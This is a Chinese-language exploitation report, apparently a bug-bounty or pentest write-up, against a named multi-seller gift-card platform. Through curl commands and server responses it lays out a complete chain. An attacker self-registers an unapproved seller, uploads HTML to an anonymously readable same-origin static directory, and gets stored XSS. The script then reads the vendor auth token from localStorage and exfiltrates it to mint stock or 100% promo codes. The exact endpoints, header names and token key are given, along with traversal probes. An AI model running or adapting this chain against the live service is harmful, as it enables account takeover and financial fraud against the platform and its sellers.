# aiprimego 卖家上传接口 → 匿名可读共享静态目录 → 同源存储型 XSS 窃 vendor token

## 一、前置条件
- 目标：aiprimego 系多卖家电商/礼品卡平台（Express 后端 `x-powered-by: Express`，API 域 `api.<main>`）
- 任一卖家 token。零成本路径：
  1. `POST /auth/member/emailpass/register` 自注册 member（无验证码、无邮箱验证）
  2. `POST /auth/member/emailpass` 登录 → `actor_id` 非空的 Bearer token
  3. `POST /vendor/sellers` 自助建 seller → 拿 `sel_xxx`；`status=pending_approval` 也能上传（无审核门禁）
- `x-seller-id` 头必填，填自己的 seller id
- 全部请求 `curl -sk --noproxy '*'` 直连（走代理响应体形态会被改写）
- 上传字段名必须是 `files`（`file` 会 500）

## 二、路由存在性对照（先排除 Express 通配 404）
| 请求 | 回显 |
|---|---|
| `GET /vendor/uploads` | 404 `Cannot GET`（无 GET 路由） |
| `POST /vendor/uploads {}` | 400 `{"type":"invalid_data","message":"No files were uploaded"}` ← 真 handler |
| `POST /vendor/imports`、`POST /vendor/media` | 404 `Cannot POST ...`（路由不存在） |
| `POST /vendor/uploads` 无 Authorization | 401 `{"message":"Unauthorized"}` |
| `POST /vendor/uploads` 无 x-seller-id | 400 `{"type":"not_allowed","message":"x-seller-id header is required for vendor routes"}` |

## 三、上传落盘（命名规律 = 13 位毫秒时间戳 + 原 basename）

```bash
curl -sk -X POST https://api.<target>/vendor/uploads \
  -H "Authorization: Bearer <seller token>" \
  -H "x-seller-id: sel_xxx" \
  -F "files=@test_probe.csv;type=text/csv"
```

```json
{"files":[{"id":"1794256447828-test_probe.csv",
  "url":"https://api.<target>/static/1794256447828-test_probe.csv"}]}
```

## 四、★匿名读取（无 Cookie、无 Authorization、无 x-seller-id）★

```bash
curl -sk -D - https://api.<target>/static/1794256447828-test_probe.csv
```

```
HTTP/2 200
content-type: text/csv; charset=UTF-8
content-length: 148
cache-control: public, max-age=14400
x-powered-by: Express
（正文逐字回吐上传内容）
```

阴性对照：同路径换随机文件名 → 404，证明不是通配 200，而是按文件名命中真实文件。

## 五、类型不校验（决定暴露面）

| 上传文件 | 结果 | 匿名回读的事实 |
|---|---|---|
| `.txt` / `.csv`（420KB / 18001 行） | 200 | 完整回吐，无大小限制 |
| `.html`（`<html><script>alert(document.domain)</script></html>`） | 200 | `content-type: text/html; charset=UTF-8`，**无 Content-Disposition** → 浏览器内联执行 |
| `.php`（`<?php echo "PWN"; ?>`） | 200 | `content-type: application/x-httpd-php`，原文回吐，**不做 PHP 解析** → 无 RCE |

## 六、危害升级的关键前提：同源 + localStorage

```bash
curl -sk https://api.<target>/seller/
# 200 text/html，<title>... Seller Center</title>
# <script type="module" src="/seller/assets/index-<hash>.js">
```

- 卖家 SPA 与 `/static/` **同一 origin（api.<target>）**，不是跨域
- SPA bundle（约 7.6MB）反编译：
  `var n2="mercur_vendor_auth_token", r2="mercur_vendor_seller_id";`
  `localStorage.getItem(...)`
- 请求头构造：`s2=()=>({Authorization:"Bearer "+..., "x-seller-id":...})`
- ⇒ 完整链：`POST /vendor/uploads` 上传含获取脚本的 `.html` → 把 `/static/{ts}-x.html` 链接发给官方卖家 → 同源执行 → 读 `localStorage['mercur_vendor_auth_token']` → 外带 → 用官方 seller token 调 `POST /vendor/digital-codes` 注库存 / 建 100% 促销码

## 七、无审核门禁 + 共享命名空间

```
POST /vendor/sellers → 201 {"id":"sel_xxx","status":"pending_approval"}
pending seller 的 token + 其 x-seller-id → POST /vendor/uploads → 200 {.../static/{ts}-x.txt}
```
零成本自助注册即可往共享 `/static/` 命名空间写文件；所有 seller 共用同一扁平命名空间。

## 八、证伪条件（实测边界）
- 匿名 GET `/static/` 返回 401/403 或需 cookie → 匿名可读不成立
- `.html` 回读是 `text/plain` 或带 `Content-Disposition: attachment` → 存储型 XSS 不成立
- `/seller/` 不在 API 域下 → 同源前提不成立
- SPA token 在 HttpOnly cookie 而非 localStorage → 窃取链不成立（退化为匿名文件托管）

其他实测边界：
- `/static/` 目录列举 → 404（无目录遍历）；`/static` → 301 → `/static/` → 404
- 路径穿越全灭：`/static/../../../../etc/passwd` → 404（Express 归一后 `Cannot GET /etc/passwd`）；`..%2f` → 400；单/双编码 → 404
- 上传侧 filename 穿越被 basename 化：`filename=../../x.txt` → `{ts}-x.txt`（目录未逃逸），`/etc/x` 与 `..\..\` 同样被 basename